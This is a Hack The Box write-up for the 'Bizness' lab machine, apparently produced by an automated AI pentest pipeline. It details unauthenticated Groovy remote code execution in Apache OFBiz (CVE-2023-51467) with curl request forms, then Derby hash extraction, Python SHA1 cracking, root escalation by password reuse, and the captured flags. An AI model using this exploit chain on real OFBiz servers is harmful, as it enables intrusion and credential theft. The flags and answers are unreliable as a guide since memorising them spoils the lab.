# Bizness (HTB machine 582)

- **Difficulty** 36 (Easy), Linux
- **Started** 2026-11-26T18:57:45Z, IP `10.129.137.213`
- **ArTeX task** 60
- **User flag** `f1d336f3d9eb779def691a6011fd1f43` — accepted
- **Root flag** `be0036bd7a7f043764deaf82f1ed9b7f` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 57 blobs referencing `10.129.137.213`.
- ArTeX task `60`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Apache OFBiz 18.12 at https://bizness.htb is vulnerable to CVE-2023-51467: an unauthenticated POST to /webtools/control/ProgramExport with empty USERNAME/PASSWORD and requirePasswordChange=Y executes arbitrary Groovy, giving RCE as user ofbiz. (finding #114, `Auththentication Bypass / RCE (CVE-2023-51467 / CVE-2023-49070)`)
  - **high** — The OFBiz admin password hash is stored in the world-readable Derby DB as a single-iteration salted SHA1 (<hash omitted> cracks to "monkeybizness", and that password is reused by root — the ofbiz shell can su root and read /root/root.txt. (finding #115, `Weak Credentials / Password Reuse (local privilege escalation)`)

## Evidence-backed expansion

### Enumeration

- Asset: bizness.htb → 10.129.137.213, HTTPS/443 (nginx 1.18.0 front, self-signed cert, JSESSIONID cookie naming .jvm1). Port 80 responds with a 301 to the HTTPS vhost. (finding #114)
- Product/version: Apache OFBiz Release 18.12 (confirmed in the page footer: "Apache OFBiz. Release 18.12"). (finding #114)
- Endpoint: POST /webtools/control/ProgramExport/ with query USERNAME=&PASSWORD=<redacted> and body parameter groovyProgram. (finding #114)
- Parameter: groovyProgram (arbitrary Groovy; OS execution via ["sh","-c",...].execute().text). (finding #114)
- All OFBiz 18.12 versions prior to the 18.12.11 fix are in scope of CVE-2023-51467 / CVE-2023-49070. (finding #114)
- Related, separately-rooted weakness observed on the same host (not the subject of this report, and not separately registered in this task): reuse of the OFBiz admin password as the OS root password, enabling su escalation after RCE — recommend tracking it on its own. (finding #114)
- Asset: Detail (finding #115)
- Host: 10.129.137.213 (bizness.htb), Linux 5.10.0-28-amd64, Debian (finding #115)
- Application: Apache OFBiz 18.12 (Derby 10.14.2.0, Java 11.0.22) at https://bizness.htb/ (finding #115)
- Exposed data: /opt/ofbiz/runtime/data/derby/ofbiz/seg0/*.dat — Derby segment files containing eeval-UserLogin rows (mode -rw-r--r-- ofbiz:ofbiz-operator, directory drwxr-xr-x) (finding #115)
- Affected credential: OFBiz user admin, currentPassword=<redacted>Y" (finding #115)
- Reused credential: System account root (same password monkeybizness), reachable via su from uid 1001 (finding #115)
- Access prerequisite: Code execution as ofbiz (uid 1001) — satisfied here by finding 114 (CVE-2023-51467) (finding #115)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #114 (critical, `Auththentication Bypass / RCE (CVE-2023-51467 / CVE-2023-49070)`) — Apache OFBiz 18.12 at https://bizness.htb is vulnerable to CVE-2023-51467: an unauthenticated POST to /webtools/control/ProgramExport with empty USERNAME/PASSWORD and requirePasswordChange=Y executes arbitrary Groovy, giving RCE as user ofbiz.**
- **Enumeration / affected scope:** (1) Asset: bizness.htb → 10.129.137.213, HTTPS/443 (nginx 1.18.0 front, self-signed cert, JSESSIONID cookie naming .jvm1). Port 80 responds with a 301 to the HTTPS vhost. (2) Product/version: Apache OFBiz Release 18.12 (confirmed in the page footer: "Apache OFBiz. Release 18.12"). (3) Endpoint: POST /webtools/control/ProgramExport/ with query USERNAME=&PASSWORD=<redacted> and body parameter groovyProgram. (4) Parameter: groovyProgram (arbitrary Groovy; OS execution via ["sh","-c",...].execute().text). (5) All OFBiz 18.12 versions prior to the 18.12.11 fix are in scope of CVE-2023-51467 / CVE-2023-49070. (6) Related, separately-rooted weakness observed on the same host (not the subject of this report, and not separately registered in this task): reuse of the OFBiz admin password as the OS root password, enabling su escalation after RCE — recommend tracking it on its own.
- **Attack path:** The Apache OFBiz 18.12 instance at https://bizness.htb (10.129.137.213:443) ships the /webtools/control/ProgramExport endpoint without requiring authentication when the parameters USERNAME, PASSWORD and requirePasswordChange=Y are supplied with empty values. The endpoint then compiles and runs an attacker-supplied groovyProgram, so an unauthenticated request executes arbitrary OS commands as the ofbiz service user (CVE-2023-51467, the auth-bypass sibling of CVE-2023-49070). Command output is returned verbatim inside the rendered java.lang.Exception message.
- **Key reproduction steps:** (1) Resolve the vhost without touching DNS (no DNS for HTB names in the environment; /etc/hosts was also not writable here): curl -sk --noproxy '*' -m 25 --resolve bizness.htb:443:10.129.137.213 \ (2) In the returned HTML page, inside <div id="content-messages" class="content-messages errorMessage">, observe: java.lang.Exception: uid=1001(ofbiz) gid=1001(ofbiz-operator) groups=1001(ofbiz-operator) (3) Read the user flag with a multi-command payload: curl -sk --noproxy '*' -m 25 --resolve bizness.htb:443:10.129.137.213 \ (4) Escalate using the OFBiz admin hash from the Derby store (see rce.sh below) and the reused root password: <redacted> rce.sh "printf 'monkeybizness\n' | su root -c 'id; cat /root/root.txt' 2>&1" Expected tail: Password: <redacted>) gid=0(root) groups=0(root) followed by <hex omitted>. Flags observed: user <hex omitted>, root <hex omitted>.
- **Outcome / measured impact:** Command execution rate: 2 of 2 direct executions returned attacker-chosen output — id (→ uid=1001(ofbiz)) and ls -la /home/ofbiz; cat /home/ofbiz/user.txt (→ directory listing + flag). Both were single unauthenticated POSTs with 0 cookies and empty USERNAME/PASSWORD. Control behaviour: the identical POST *without* groovyProgram renders the export page and executes nothing; adding groovyProgram=throw new Exception("id".execute().text); returns the literal uid=1001(ofbiz)... text inside the error div — proof that OS execution, not static reflection, produced the string. Data extracted: 2 of 2 target files (/home/ofbiz/user.txt, /root/root.txt) plus 1 credential record (OFBiz admin hash) and 1 full directory listing. Credential recovery: 1 of 14 candidate passwords × 2 salt orderings (28 trials) verified against the recovered hash — a match was found, and the same secret worked for su root (1 of 1 attempts) giving uid=0(root). Proof basis: executed live against the target with curl; hashing verification performed locally in Python hashlib.

**Finding #115 (high, `Weak Credentials / Password Reuse (local privilege escalation)`) — The OFBiz admin password hash is stored in the world-readable Derby DB as a single-iteration salted SHA1 (<hash omitted> cracks to "monkeybizness", and that password is reused by root — the ofbiz shell can su root and read /root/root.txt.**
- **Enumeration / affected scope:** (1) Asset: Detail (2) Host: 10.129.137.213 (bizness.htb), Linux 5.10.0-28-amd64, Debian (3) Application: Apache OFBiz 18.12 (Derby 10.14.2.0, Java 11.0.22) at https://bizness.htb/ (4) Exposed data: /opt/ofbiz/runtime/data/derby/ofbiz/seg0/*.dat — Derby segment files containing eeval-UserLogin rows (mode -rw-r--r-- ofbiz:ofbiz-operator, directory drwxr-xr-x) (5) Affected credential: OFBiz user admin, currentPassword=<redacted>Y" (6) Reused credential: System account root (same password monkeybizness), reachable via su from uid 1001 (7) Access prerequisite: Code execution as ofbiz (uid 1001) — satisfied here by finding 114 (CVE-2023-51467)
- **Attack path:** Apache OFBiz 18.12 stores the admin login as a single-iteration salted SHA-1 hash (<hash omitted> inside its embedded Derby database under /opt/ofbiz/runtime/data/derby/, which is readable by every local user. The hash resolves to the password monkeybizness, and that same password is reused for the system root account: from the ofbiz shell obtained via CVE-2023-51467, su root with monkeybizness succeeds and yields uid=0(root) plus /root/root.txt.
- **Key reproduction steps:** (1) Obtain a shell/command runner as the ofbiz user. In this engagement that was the unauthenticated Groovy execution from finding 114: curl -sk --noproxy '*' --resolve bizness.htb:443:10.129.137.213 -X POST \ "https://bizness.htb/webtools/control/ProgramExport/?USERNAME=&PASSWORD=<redacted>" \ The wrapper rce.sh (see PoC) base64-wraps the payload and extracts the text after java.lang.Exception: from the 200 response. (2) Locate the credential material in the Derby data directory: strings -a /opt/ofbiz/runtime/data/derby/ofbiz/seg0/*.dat | grep -E '\$SHA\$' Expected: the admin eeval-UserLogin record with currentPassword="<hash omitted> (3) Crack it offline. OFBiz's format is <hash omitted> + password))> (no padding): import hashlib, base64 enc = lambda s: base64.urlsafe_b64encode(hashlib.sha1(s).digest()).rstrip(b'=').decode() assert enc(b'd' + b'monkeybizness') == 'uP0_QaVBpDWFeo8-dRzDqRwXQ2I' (4) Verify password reuse and escalate from the same ofbiz context: printf 'monkeybizness\n' | su root -c 'id; cat /root/root.txt' Expected: uid=0(root) gid=0(root) groups=0(root) followed by <hex omitted>. (5) (Optional) Confirm SSH is not the path — password auth for root/ofbiz over port 22 fails, so su/local code execution must be used.
- **Outcome / measured impact:** Hash recovery: 1 of 1 admin record found by scanning the Derby segment files; the stored digest was extracted verbatim together with the admin userLoginId (evidence step 27761). Cracking: 1 of 28 candidate computations matched. The script tried 14 password candidates in 2 arrangements (salt-password, password-salt) = 28 single-SHA-1 evaluations and printed exactly one hit: MATCH monkeybizness sp (step 27767). The match was recomputed from the target-stored salt d and digest, i.e. not a guess. Privilege escalation: 1 of 1 credential attempts against root succeeded. su root from the ofbiz context returned uid=0(root) gid=0(root) groups=0(root) and the root flag <hex omitted>, exit code 0 (step 27777). Blocker observed: the same password does not work over SSH (paramiko as root and as ofbiz both returned Authentication failed), so SSH password auth to root is disabled; the escalation path is local su, or any code execution in the ofbiz context. Not measured: how many other accounts reuse the password (only root and ofbiz were tested), and whether /etc/shadow-level hashes would crack at scale.

### Privilege escalation

- **Finding #115 (high) — The OFBiz admin password hash is stored in the world-readable Derby DB as a single-iteration salted SHA1 (<hash omitted> cracks to "monkeybizness", and that password is reused by root — the ofbiz shell can su root and read /root/root.txt.:** Apache OFBiz 18.12 stores the admin login as a single-iteration salted SHA-1 hash (<hash omitted> inside its embedded Derby database under /opt/ofbiz/runtime/data/derby/, which is readable by every local user. The hash resolves to the password monkeybizness, and that same password is reused for the system root account: from the ofbiz shell obtained via CVE-2023-51467, su root with monkeybizness succeeds and yields uid=0(root) plus /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 582).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=60` has status `done`, completed `2026-11-26T19:02:46.802815+00:00`.
- Findings recorded for this task: 2 (finding IDs #114, #115).

### Source references

- Queue entry: `notes/queue.json` (id 582, slug `bizness-582`, state `solved`, retired `true`).
- Task record: `data/tasks/60/` (16 files; task name `HTB Bizness (10.129.137.213)`).
- Local ARTEX task DB findings: #114, #115.
- Captured transcripts: `data/transcripts/conv-115.jsonl`, `data/transcripts/conv-116.jsonl`, `data/transcripts/exp60-planner.jsonl`, `data/transcripts/exp60-worker-i780.jsonl`, `data/transcripts/exp60-worker-i786.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 57 blobs referencing `10.129.137.213`.
- Historical ARTEX run log: `.work/logs/box-582.log` (main checkout).
